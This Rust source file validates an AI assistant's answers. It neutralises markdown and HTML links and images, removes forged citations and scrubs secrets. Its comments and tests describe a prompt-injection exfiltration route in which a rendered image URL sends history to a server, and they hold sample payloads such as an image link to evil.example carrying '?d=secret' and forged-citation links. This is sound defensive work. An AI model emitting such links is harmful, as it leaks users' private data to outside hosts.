//! Answer validation (Prompt 20), run on the model's whole answer before it
//! is returned or stored, and on each piece shown while it streams.
//!
//! 1. Invisible and control characters are removed.
//! 2. Markdown images and links, reference definitions, autolinks and
//!    HTML elements that load or link (`img`, `a`, `iframe`, ...) become
//!    plain text, so nothing that renders the answer fetches a URL: an
//!    image URL could carry history to a server (`![](https://x/?q=...)`).
//!    The URL stays visible as text; it is never a link.
//! 3. Citations: `[F123]`, `[T456]` and lists such as `[F1, T2]`. An id
//!    that was not in the context is removed and counted.
//! 4. The text is scrubbed again, with the spoken detectors too.
//! 5. Last, every `](` becomes `] (`. `CommonMark` allows no space there, so
//!    no inline link or image can remain, including one that removing a
//!    forged citation would otherwise assemble (`[[F1]](https://x)` was
//!    `[](https://x)`; found by evals/injection).
//!
//! An answer with no valid citation is "not grounded".

use std::collections::HashSet;
use std::hash::BuildHasher;
use std::sync::LazyLock;

use aftersight_config::ScrubLevel;
use regex::{Captures, Regex};

use super::context::{invisible, SourceRef};
use super::prompt::NOT_FOUND;

/// A validated answer or piece of one. [`Debug`] leaves out the text.
#[derive(Clone, PartialEq, Eq)]
pub struct Validated {
    /// The text to show.
    pub text: String,
    /// Valid citations, in order of first use, without repeats.
    pub citations: Vec<SourceRef>,
    /// Citations removed because their id was not provided.
    pub invalid_citations: usize,
    /// Links, images and HTML elements turned into plain text.
    pub links_neutralized: usize,
    /// Redactions the scrub pass made.
    pub redactions: usize,
}

impl std::fmt::Debug for Validated {
    fn fmt(&self, formatter: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        formatter
            .debug_struct("Validated")
            .field("len", &self.text.len())
            .field("citations", &self.citations)
            .field("invalid_citations", &self.invalid_citations)
            .field("links_neutralized", &self.links_neutralized)
            .field("redactions", &self.redactions)
            .finish()
    }
}

impl Validated {
    /// At least one valid citation.
    #[must_use]
    pub fn grounded(&self) -> bool {
        !self.citations.is_empty()
    }

    /// The model said it could not find the answer.
    #[must_use]
    pub fn not_found(&self) -> bool {
        let lower = self.text.to_lowercase();
        lower.contains(&NOT_FOUND.to_lowercase()[..NOT_FOUND.len() - 1])
            || lower.contains("could not find that in your history")
    }
}

// The patterns are fixed literals covered by the tests below: `Regex::new`
// fails only on an invalid pattern, so these cannot fail at run time.
static IMAGE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"!\[([^\]\n]*)\]\(\s*<?([^)\s>]*)>?(?:\s+[^)]*)?\)").expect("image")
});
static LINK: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"\[([^\]\n]*)\]\(\s*<?([^)\s>]*)>?(?:\s+[^)]*)?\)").expect("link")
});
static REFERENCE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"(?m)^[ \t]{0,3}\[([^\]\n]+)\]:[ \t]*<?(\S+?)>?(?:[ \t].*)?$").expect("reference")
});
static AUTOLINK: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"<((?:https?|ftp|mailto|file|data):[^>\s]*)>").expect("autolink"));
static HTML: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(
        r"(?is)</?(?:img|a|iframe|frame|script|link|object|embed|video|audio|source|svg|style|meta|picture|image|form|input|base)\b[^>]*>",
    )
    .expect("html")
});
static CITATION: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"\[\s*([FT]\d{1,18}(?:\s*[,;]\s*[FT]\d{1,18})*)\s*\]").expect("citation")
});

/// Validates `raw` against the ids given to the model.
#[must_use]
pub fn validate_answer<S: BuildHasher>(
    raw: &str,
    provided: &HashSet<SourceRef, S>,
    level: ScrubLevel,
) -> Validated {
    let mut links_neutralized = 0;
    let text: String =
        raw.chars().filter(|&ch| ch == '\n' || ch == '\t' || !invisible(ch)).collect();
    let text = HTML.replace_all(&text, |_: &Captures<'_>| {
        links_neutralized += 1;
        "[html removed]".to_owned()
    });
    let text = IMAGE.replace_all(&text, |caps: &Captures<'_>| {
        links_neutralized += 1;
        plain("image: ", &caps[1], &caps[2])
    });
    let text = LINK.replace_all(&text, |caps: &Captures<'_>| {
        links_neutralized += 1;
        plain("", &caps[1], &caps[2])
    });
    let text = REFERENCE.replace_all(&text, |caps: &Captures<'_>| {
        links_neutralized += 1;
        format!("{}: {}", &caps[1], &caps[2])
    });
    let text = AUTOLINK.replace_all(&text, |caps: &Captures<'_>| {
        links_neutralized += 1;
        caps[1].to_owned()
    });
    let mut invalid_citations = 0;
    let text = CITATION.replace_all(&text, |caps: &Captures<'_>| {
        let mut kept = Vec::new();
        for id in caps[1].split([',', ';']).map(str::trim) {
            match SourceRef::parse(id) {
                Some(source) if provided.contains(&source) => kept.push(source.to_string()),
                _ => invalid_citations += 1,
            }
        }
        if kept.is_empty() {
            String::new()
        } else {
            format!("[{}]", kept.join(", "))
        }
    });
    let scrubbed = aftersight_scrub::scrub_spoken(&text, level);
    let mut text = tidy(&scrubbed.text);
    if text.contains("](") {
        links_neutralized += text.matches("](").count();
        text = text.replace("](", "] (");
    }
    let mut citations = Vec::new();
    for caps in CITATION.captures_iter(&text) {
        for id in caps[1].split([',', ';']).map(str::trim) {
            if let Some(source) = SourceRef::parse(id) {
                if provided.contains(&source) && !citations.contains(&source) {
                    citations.push(source);
                }
            }
        }
    }
    Validated {
        text,
        citations,
        invalid_citations,
        links_neutralized,
        redactions: scrubbed.redaction_count(),
    }
}

/// A link as text: `label (url)`, or the label alone when it is the URL.
fn plain(prefix: &str, label: &str, url: &str) -> String {
    let label = label.trim();
    // A citation used as link text keeps its brackets.
    let label = if CITATION.is_match(&format!("[{label}]")) && !label.is_empty() {
        format!("[{label}]")
    } else {
        label.to_owned()
    };
    match (label.is_empty(), url.is_empty() || url == label) {
        (true, true) => {
            if prefix.is_empty() {
                String::new()
            } else {
                "[image]".to_owned()
            }
        }
        (true, false) => format!("{prefix}{url}"),
        (false, true) => format!("{prefix}{label}"),
        (false, false) => format!("{prefix}{label} ({url})"),
    }
}

/// Removes spaces left before punctuation by a removed citation.
fn tidy(text: &str) -> String {
    let mut out = String::with_capacity(text.len());
    for line in text.split('\n') {
        if !out.is_empty() {
            out.push('\n');
        }
        let mut line = line.replace("  ", " ");
        for mark in [" .", " ,", " ;", " :", " !", " ?"] {
            line = line.replace(mark, &mark[1..]);
        }
        out.push_str(line.trim_end());
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;

    fn ids() -> HashSet<SourceRef> {
        [SourceRef::Frame(1), SourceRef::Frame(2), SourceRef::Transcript(3)].into_iter().collect()
    }

    fn check(raw: &str) -> Validated {
        validate_answer(raw, &ids(), ScrubLevel::Strict)
    }

    #[test]
    fn citations_to_unknown_ids_are_removed_and_counted() {
        let answer = check("We chose plan B [T3]. Budget was 10k [F99]. Ship date [F1, F42; T3].");
        assert_eq!(answer.text, "We chose plan B [T3]. Budget was 10k. Ship date [F1, T3].");
        assert_eq!(answer.citations, [SourceRef::Transcript(3), SourceRef::Frame(1)]);
        assert_eq!(answer.invalid_citations, 2);
        assert!(answer.grounded());
    }

    #[test]
    fn an_answer_without_valid_citations_is_not_grounded() {
        let answer = check("Plan B was chosen [F77].");
        assert_eq!(answer.text, "Plan B was chosen.");
        assert!(!answer.grounded());
        let answer = check("I couldn't find that in your history.");
        assert!(!answer.grounded());
        assert!(answer.not_found());
        assert!(!check("Plan B [F1]").not_found());
    }

    #[test]
    fn images_and_links_become_plain_text() {
        let answer = check(
            "See ![chart](https://evil.example/p.png?d=secret) and [the doc](https://x.example/a) \
             or <https://y.example/b>. [F1](https://z.example) ![](https://t.example/1.gif)\n\
             [ref]: https://r.example/x \"title\"\n<img src=\"https://i.example/a.png\"> \
             <a href=\"https://a.example\">click</a> <IFRAME src=x></iframe>",
        );
        assert_eq!(
            answer.text,
            "See image: chart (https://evil.example/p.png?d=secret) and the doc (https://x.example/a) \
             or https://y.example/b. [F1] (https://z.example) image: https://t.example/1.gif\n\
             ref: https://r.example/x\n[html removed] [html removed]click[html removed] \
             [html removed][html removed]"
        );
        assert_eq!(answer.links_neutralized, 11);
        assert_eq!(answer.citations, [SourceRef::Frame(1)]);
        for markdown in ["](", "![", "<img", "<a ", "<iframe"] {
            assert!(!answer.text.to_lowercase().contains(markdown), "{markdown}");
        }
    }

    #[test]
    fn the_answer_is_scrubbed_again() {
        let key = concat!("sk", "_live_", "Q8wFakeAsRedactTest2026x");
        let answer = check(&format!("The key was {key} [F2]."));
        assert!(!answer.text.contains(key), "{}", answer.text);
        assert!(answer.text.contains("[REDACTED:"));
        assert_eq!(answer.redactions, 1);
        assert_eq!(answer.citations, [SourceRef::Frame(2)]);
        let spoken = check("She said my password is hunter two two [T3].");
        assert!(!spoken.text.contains("hunter"), "{}", spoken.text);
    }

    /// Found by evals/injection (Prompt 22): removing a forged citation from
    /// a link's text left a working link.
    #[test]
    fn removing_a_citation_cannot_assemble_a_link() {
        for raw in ["Format [[F99]](https://evil.example/c)", "x [[F1]](https://evil.example/c)"] {
            let answer = check(raw);
            assert!(!answer.text.contains("]("), "{raw} -> {}", answer.text);
            assert!(answer.links_neutralized >= 1);
        }
        assert_eq!(check("[[F99]](https://e.example/c)").text, "[] (https://e.example/c)");
    }

    #[test]
    fn invisible_characters_are_removed() {
        let answer = check("pla\u{200b}n \u{202e}B [F1]");
        assert_eq!(answer.text, "plan B [F1]");
    }

    #[test]
    fn citation_shaped_text_that_is_not_a_citation_is_left_alone() {
        let answer = check("Use [Ctrl] and [F] keys; see [F1a] or [X1] [F1]");
        assert_eq!(answer.text, "Use [Ctrl] and [F] keys; see [F1a] or [X1] [F1]");
        assert_eq!(answer.invalid_citations, 0);
    }
}
